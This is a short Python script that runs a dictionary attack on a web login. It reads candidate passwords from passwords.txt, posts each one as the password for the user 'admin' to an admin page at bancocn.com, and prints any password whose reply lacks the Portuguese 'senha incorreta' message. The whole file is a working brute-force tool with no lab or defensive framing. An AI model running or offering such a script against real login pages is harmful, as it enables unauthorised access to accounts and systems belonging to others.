import requests

with open("passwords.txt", "r") as file:
    wordlist = file.read().splitlines()

    for word in wordlist:
        data = {"user":"admin", "password": word}
        response = requests.post("http://www.bancocn.com/admin/index.php", data=data)
        if "senha incorreta" not in response.text:
            print("Senha correta: {}".format(word))
